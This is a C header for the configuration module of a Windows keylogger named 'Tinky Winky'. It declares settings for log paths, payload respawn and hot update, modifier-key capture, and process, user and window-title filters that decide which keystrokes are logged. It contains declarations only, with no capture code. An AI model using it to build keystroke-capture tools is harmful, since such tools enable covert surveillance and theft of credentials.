/* Tinky Winky - configuration module (interface).
 *
 * Owns everything about tinky.ini: the parsed shape, the parser, and the
 * case-insensitive membership test used by the keylogger's filters.
 */
#ifndef TINKY_CONFIG_H
#define TINKY_CONFIG_H

#include "tinky.h"

typedef struct tinky_config {
    wchar_t path[TINKY_PATH];               /* absolute log file path         */
    DWORD   max_kb;                         /* rotate above this, 0 = never   */
    DWORD   flush_ms;                       /* idle time before a block ends  */
    DWORD   restart_ms;                     /* payload respawn delay          */
    BOOL    hot_update;                     /* restart payload when replaced  */
    BOOL    capture_modifiers;              /* log [SHIFT] / [CTRL] alone     */
    BOOL    json_output;                    /* JSON lines instead of text     */
    wchar_t ignore_processes[TINKY_LIST];   /* comma separated, may be empty  */
    wchar_t ignore_users[TINKY_LIST];
    wchar_t ignore_titles[TINKY_LIST];      /* window title substrings        */
    wchar_t only_titles[TINKY_LIST];        /* when set, log only these titles*/
} tinky_config;

/* Fills cfg with defaults, then with whatever ini provides. A missing ini is
 * not an error: the defaults are the documented behaviour. Values are clamped
 * to the ranges declared in tinky.h. */
void config_load(tinky_config *cfg, const wchar_t *ini, const wchar_t *base);

/* Case-insensitive membership test over a comma separated list. Scans in place:
 * no copy, so a long list is never truncated. */
BOOL list_has(const wchar_t *list, const wchar_t *item);

/* Same, but each list entry is matched as a substring of `item`. */
BOOL list_contains(const wchar_t *list, const wchar_t *item);

/* Window-title filter: an allow list restricts capture, a deny list vetoes it.
 * Both are case-insensitive substring matches; empty lists impose no rule. */
BOOL title_allowed(const tinky_config *cfg, const wchar_t *title);

#endif /* TINKY_CONFIG_H */
